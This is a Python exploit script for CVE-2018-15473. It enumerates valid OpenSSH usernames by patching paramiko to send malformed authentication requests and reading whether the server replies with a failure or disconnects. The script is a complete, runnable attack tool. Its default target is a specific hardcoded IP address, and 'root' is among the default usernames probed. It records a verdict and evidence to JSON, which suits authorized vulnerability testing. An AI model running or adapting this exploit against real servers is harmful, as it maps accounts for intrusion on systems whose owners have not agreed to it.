#!/usr/bin/env python3
"""CVE-2018-15473 OpenSSH username enumeration oracle (malformed USERAUTH_REQUEST).

Vulnerable OpenSSH (< 7.7) bails out for an invalid user before parsing the
method-specific payload of SSH_MSG_USERAUTH_REQUEST, so an invalid user gets
SSH_MSG_USERAUTH_FAILURE while a valid user reaches the method parser, hits a
truncated/malformed payload and gets disconnected.  Patched sshd parses first
for every user (both get disconnected -> no oracle).

Modes (no credentials are ever sent):
  --method publickey  classic exploit packet: have_signature boolean omitted
  --method password   enabled-method variant for servers with pubkey disabled:
                      method "password" with a completely empty payload
                      (sshd's userauth_passwd fails on packet_get_string; no
                      password bytes reach authentication / logging)

Outcomes per username:
  INVALID                     explicit USERAUTH_FAILURE (bad-user fast path)
  DISCONNECT_NO_FAILURE_MSG   transport shut down / EOF / protocol error
  NO_FAILURE_REPLY:<Exc>      other disconnect shape
"""
import argparse, datetime, hashlib, json, socket, sys, time
import paramiko
from paramiko import Message, RSAKey, Transport
from paramiko.auth_handler import AuthHandler
from paramiko.common import MSG_USERAUTH_REQUEST
from paramiko.ssh_exception import AuthenticationException

METHOD = "publickey"


def _malformed_service_accept(self, m):
    service = m.get_text()
    if service != "ssh-userauth":
        return
    m2 = Message()
    m2.add_byte(bytes((MSG_USERAUTH_REQUEST,)))
    m2.add_string(self.username)
    m2.add_string("ssh-connection")
    if METHOD == "password":
        m2.add_string("password")
        # malformed: empty payload (no password string at all)
    else:
        m2.add_string("publickey")
        # malformed: have_signature boolean intentionally omitted
        key_type, bits = self._get_key_type_and_bits(self.private_key)
        algorithm = self._finalize_pubkey_algorithm(key_type)
        m2.add_string(algorithm)
        m2.add_string(bits)
    self.transport._send_message(m2)


_orig_failure = AuthHandler._parse_userauth_failure


def _parse_failure(self, m):
    self.transport._enum_failure = True
    return _orig_failure(self, m)


AuthHandler._parse_service_accept = _malformed_service_accept
AuthHandler._parse_userauth_failure = _parse_failure


def probe(host, port, user, key, timeout):
    t0 = time.time()
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    t = Transport(sock)
    t.banner_timeout = timeout
    t.auth_timeout = timeout
    t._enum_failure = False
    try:
        try:
            t.start_client(timeout=timeout)
        except Exception as e:
            return {"user": user, "outcome": "KEX_ERROR", "error": type(e).__name__ + ": " + str(e),
                    "elapsed_ms": round((time.time() - t0) * 1000)}
        try:
            if METHOD == "password":
                t.auth_password(user, "not-a-real-password")
            else:
                t.auth_publickey(user, key)
            outcome = "AUTH_SUCCESS_UNEXPECTED"
            err = ""
        except AuthenticationException as e:
            err = str(e)
            outcome = "INVALID" if t._enum_failure else "DISCONNECT_NO_FAILURE_MSG"
        except Exception as e:
            outcome = "NO_FAILURE_REPLY:" + type(e).__name__
            err = str(e)[:160]
        return {"user": user, "outcome": outcome, "error": err,
                "elapsed_ms": round((time.time() - t0) * 1000)}
    finally:
        try:
            t.close()
        except Exception:
            pass


def main():
    global METHOD
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="38.55.99.8")
    ap.add_argument("--port", type=int, default=22)
    ap.add_argument("--method", choices=("publickey", "password"), default="publickey")
    ap.add_argument("--users", default="root,nonexistent_probe_9f3a")
    ap.add_argument("--delay", type=float, default=0.5)
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--out", default="")
    args = ap.parse_args()
    METHOD = args.method

    key = RSAKey.generate(2048)
    results = []
    for i, u in enumerate(args.users.split(",")):
        u = u.strip()
        if not u:
            continue
        if i:
            time.sleep(args.delay)
        try:
            r = probe(args.host, args.port, u, key, args.timeout)
        except Exception as e:
            r = {"user": u, "outcome": "CONNECT_ERROR:" + type(e).__name__, "error": str(e)[:160]}
        results.append(r)
        print(r, flush=True)

    outcomes = {r["user"]: r["outcome"] for r in results}
    has_invalid = any(v == "INVALID" for v in outcomes.values())
    has_valid_path = any(v.startswith("NO_FAILURE_REPLY") or v == "DISCONNECT_NO_FAILURE_MSG"
                         for v in outcomes.values())
    all_valid_path = all(v.startswith("NO_FAILURE_REPLY") or v == "DISCONNECT_NO_FAILURE_MSG"
                         for v in outcomes.values())
    if has_invalid and has_valid_path:
        verdict = "ENUMERATION_ORACLE_WORKS"
    elif has_invalid and not has_valid_path:
        verdict = "ALL_INVALID_OR_NO_VALID_TESTED"
    elif all_valid_path:
        verdict = "NO_ORACLE_PATCHED_OR_METHOD_GATED"
    else:
        verdict = "INCONCLUSIVE"

    ev = {
        "ts": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "host": args.host, "port": args.port, "cve": "CVE-2018-15473",
        "method": args.method,
        "script_sha256": hashlib.sha256(open(__file__, "rb").read()).hexdigest(),
        "paramiko": paramiko.__version__,
        "results": results, "verdict": verdict,
    }
    if args.out:
        json.dump(ev, open(args.out, "w"), ensure_ascii=False, indent=1)
    print("VERDICT", verdict)
    return 0 if verdict == "ENUMERATION_ORACLE_WORKS" else 1


if __name__ == "__main__":
    sys.exit(main())
